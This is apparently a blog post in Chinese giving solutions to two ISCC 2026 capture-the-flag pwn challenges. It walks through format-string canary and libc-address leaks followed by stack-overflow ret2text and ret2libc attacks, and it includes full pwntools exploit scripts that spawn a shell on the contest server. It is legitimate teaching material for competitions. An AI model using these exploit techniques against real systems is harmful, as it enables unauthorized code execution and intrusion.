---
title: ISCC 2026 PWN 题解
tags:
  - CTF
  - 题解
  - pwn
  - 比赛：ISCC 2026
categories:
  - - CTF题解
    - Pwn
date: 2026-05-04 17:00:50
---


# ISCC 2026 PWN 题解

# 校赛

## pwn-1: stack

### 分析

| 保护机制 | 状态 |
|----------|------|
| Arch     | i386-32-little |
| RELRO    | Partial RELRO |
| Stack    | Canary found |
| NX       | NX enabled |
| PIE      | No PIE (0x8048000) |
| Stripped | No |

中规中矩，仅没有PIE保护。

漏洞在 `vuln` 函数中

```c
unsigned int vuln()
{
  int i; // [esp+4h] [ebp-74h]
  char buf[100]; // [esp+8h] [ebp-70h] BYREF
  unsigned int v3; // [esp+6Ch] [ebp-Ch]

  v3 = __readgsdword(0x14u);
  for ( i = 0; i <= 1; ++i )
  {
    read(0, buf, 0x200u);
    printf(buf);
  }
  return __readgsdword(0x14u) ^ v3;
}
```

有两个漏洞，一个栈溢出漏洞，一个格式化字符串漏洞。

检索一下字符串，可以找到 `/bin/sh`

![image-20260504170800038](ISCC2026-pwn-wp/image-20260504170800038.webp)

交叉引用可以找到后门函数 `getshell`，地址：`0x080491C6`

所以总体来说这是一道ret2text，但是在一处之前我们需要使用格式化字符串泄露canary值

![image-20260504171837392](ISCC2026-pwn-wp/image-20260504171837392.webp)

可以看到偏移是6

然后使用gdb调试，查看格式化字符串距离canary的偏移

![image-20260504172128796](ISCC2026-pwn-wp/image-20260504172128796.webp)

计算出偏移是25，总共的偏移是31。

```c
  for ( i = 0; i <= 1; ++i )
  {
    read(0, buf, 0x200u);
    printf(buf);
  }
```

程序一共可以让我们构造两次输入，所以我们第一次泄露canary，第二次ret2libc

### EXP

```python
#!/bin/python
# _*_ coding: utf-8 _*_

from pwn import *

context(arch = 'i386', os = 'linux')
context.terminal = ['konsole', '-e']
context.log_level = 'debug'
context.binary = './pwn1'
e = ELF('./pwn1')
libc = e.libc
# libc = ELF('')
host = "39.96.193.120"
post = 10004
if args['RE']:
    io = remote(host, post)
else:
    io = process('./pwn1')

def debug():
    gdb.attach(io)
    pause()

# ===== lambda =====
sa  = lambda s, d: io.sendafter(s, d)       # send after
sla = lambda s, d: io.sendlineafter(s, d)   # sendline after  
sl  = lambda d:    io.sendline(d)           # sendline
sd  = lambda d:    io.send(d)               # send
ru  = lambda s:    io.recvuntil(s)          # recvuntil
rc  = lambda n:    io.recv(n)               # recv n bytes
rl  = lambda :     io.recvline()            # recvline
ti  = lambda :     io.interactive()         # interactive
lg  = lambda s, v:    log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))

# ===== main =====
def main():
    backdoor = 0x080491C7
    offset = 6

    sd(b"%31$p.END\x00")
    rl()
    leak = ru(b".END")
    print(leak)
    canary = int(leak.split(b'.END')[0], 16)
    lg("canary", canary)

    payload = b'a'*(0x70 - 0xC) +p32(canary) + b'a' * 0xC + p32(backdoor)
    sd(payload)

# ===== exec =====
if __name__ == '__main__':
    main() 
    ti()

```

## pwn-2: permission

### 分析

| 保护机制 | 状态 |
|----------|------|
| Arch     | i386-32-little |
| RELRO    | Partial RELRO |
| Stack    | No canary found |
| NX       | NX enabled |
| PIE      | No PIE (0x8048000) |
| Stripped | No |

没有 Canary 保护，也没有 pie 保护

```c
ssize_t vuln()
{
  _BYTE buf[140]; // [esp+8h] [ebp-90h] BYREF

  write(1, "Input:\n", 7u);
  return read(0, buf, 0x100u);
}
```

定位到漏洞函数 `vuln` 拥有栈溢出漏洞，交叉引用查看其调用函数。

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  char s[32]; // [esp+0h] [ebp-28h] BYREF
  int *p_argc; // [esp+20h] [ebp-8h]

  p_argc = &argc;
  init();
  puts("Ready to begin the game? A simple conversation can change everything.");
  puts("Hope you have a good time here.");
  memset(s, 0, sizeof(s));
  read(0, s, 0x20u);
  printf(s);
  if ( *(_DWORD *)x == 5 )
    vuln();
  else
    puts("Alright, it doesn't matter.");
  return 0;
}
```

需要满足 `*(_DWORD *)x == 5`才能进入 `vuln`函数，这里是双层解引用，实际上是让 `.data` 段的 `target_val` 等于 5，该变量的地址是 `0x0804C030`

同时发现，`main`函数中有格式化字符串漏洞，可以利用该漏洞更改`target_val`的值。

目前确定的利用链是：格式化字符串改`target_val` --> 进入 `vuln` 函数 --> 栈溢出

但是发现没有 `/bin/sh`和`system`，所以推测是 ret2libc。

寻常的ret2libc最少需要两次栈溢出，但是这里只有一次，所以我们还是要利用格式化字符串来泄露 libc 上的地址，这里我们泄露puts的真实地址

最后在`vuln`函数中栈溢出构造ret2libc

### EXP

```c
#!/bin/python
# _*_ coding: utf-8 _*_

from pwn import *

context(arch = 'i386', os = 'linux')
context.terminal = ['konsole', '-e']
context.log_level = 'debug'
context.binary = './pwn2'
e = ELF('./pwn2')
#libc = e.libc
libc = ELF('./libc6-i386_2.31-0ubuntu9.17_amd64.so')
host = "39.96.193.120"
post = 10000
if args['RE']:
    io = remote(host, post)
else:
    io = process('./pwn2')

def debug():
    gdb.attach(io)
    pause()

# ===== lambda =====
sa  = lambda s, d: io.sendafter(s, d)       # send after
sla = lambda s, d: io.sendlineafter(s, d)   # sendline after  
sl  = lambda d:    io.sendline(d)           # sendline
sd  = lambda d:    io.send(d)               # send
ru  = lambda s:    io.recvuntil(s)          # recvuntil
rc  = lambda n:    io.recv(n)               # recv n bytes
rl  = lambda :     io.recvline()            # recvline
ti  = lambda :     io.interactive()         # interactive
lg  = lambda s, v:    log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))

# ===== main =====
def main():
    target_val = 0x0804C030
    offset = 4
    payload = b"%5c%6$na" + p32(target_val) + b"bbbb" + b"%9$s" + p32(e.got['puts'])
    print(payload)
    sla(b"good time here.", payload)
    ru(b'bbbb')
    puts_addr = u32(ru(b'\xf7')[-4:])
    lg("puts_addr", puts_addr)
    libc_base = puts_addr - libc.sym['puts']
    lg("libc_base", libc_base)
    system_addr = libc_base + libc.sym['system']
    sh_addr = libc_base + next(libc.search(b'/bin/sh\x00'))

    payload = b'a' * (0x90 + 0x4) + p32(system_addr) + p32(0) + p32(sh_addr)
    sla("Input:\n", payload)
    #debug()
    


# ===== exec =====
if __name__ == '__main__':
    main() 
 
```

